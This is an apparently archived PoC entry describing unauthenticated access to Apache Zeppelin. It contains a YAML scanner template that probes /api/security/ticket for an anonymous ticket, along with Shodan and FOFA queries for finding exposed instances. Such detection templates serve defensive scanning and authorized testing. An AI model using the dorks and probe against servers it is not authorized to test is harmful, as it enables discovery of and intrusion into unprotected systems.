---
title: 'zeppelin-unauth: Apache Zeppelin - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Zeppelin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zeppelin-unauth.yaml
biupoc_url: https://poc.biu.life/ti/AZGQhTrG2-K41-VSB0oflfGSlnMajOHgpFlXuAyCrO2PtNWXBLXlPilVLausa-aK7Sy-qvEYrX-Nu0CcHqQND2hdv6sotYCA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-zeppelin-unauth.yaml
- https://www.ameeba.com/blog/cve-2024-41169-unauthenticated-access-to-server-resources-via-apache-zeppelin/
- https://github.com/advisories/GHSA-7pgf-ppxw-8624
- https://nvd.nist.gov/vuln/detail/CVE-2024-41169
- https://zeppelin.apache.org/security.html
- https://advisories.gitlab.com/maven/org.apache.zeppelin/zeppelin-interpreter/CVE-2024-41169/
- https://stack.watch/vuln/CVE-2024-41169/
- https://access.redhat.com/security/cve/cve-2024-41169
---

# zeppelin-unauth: Apache Zeppelin - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AZGQhTrG2-K41-VSB0oflfGSlnMajOHgpFlXuAyCrO2PtNWXBLXlPilVLausa-aK7Sy-qvEYrX-Nu0CcHqQND2hdv6sotYCA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Zeppelin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Zeppelin server was able to be accessed because no authentication was required.shodan: title:"Zeppelin"fofa: title="Zeppelin"

## PoC

```yaml
id: zeppelin-unauth

info:
  name: Apache Zeppelin - Unauthenticated Access
  author: j4vaovo
  severity: high
  verified: true
  description: |-
    Apache Zeppelin server was able to be accessed because no authentication was required.
    shodan: title:"Zeppelin"
    fofa: title="Zeppelin"
  reference:
    - https://www.adminxe.com/2172.html
  tags: misconfig,apache,zeppelin,unauth
  created: 2023/06/17

rules:
  r0:
    request:
      method: GET
      path: /api/security/ticket
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'status":"OK') &&
      response.body.bcontains(b'"ticket":"anonymous"')
expression: r0()
```

独立文件：[`pocs/2025/2025_zeppelin-unauth-apache-zeppelin-unauthenticated-access.yaml`](../../pocs/2025/2025_zeppelin-unauth-apache-zeppelin-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zeppelin-unauth.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-zeppelin-unauth.yaml
- https://www.ameeba.com/blog/cve-2024-41169-unauthenticated-access-to-server-resources-via-apache-zeppelin/
- https://github.com/advisories/GHSA-7pgf-ppxw-8624
- https://nvd.nist.gov/vuln/detail/CVE-2024-41169
- https://zeppelin.apache.org/security.html
- https://advisories.gitlab.com/maven/org.apache.zeppelin/zeppelin-interpreter/CVE-2024-41169/
- https://stack.watch/vuln/CVE-2024-41169/
- https://access.redhat.com/security/cve/cve-2024-41169
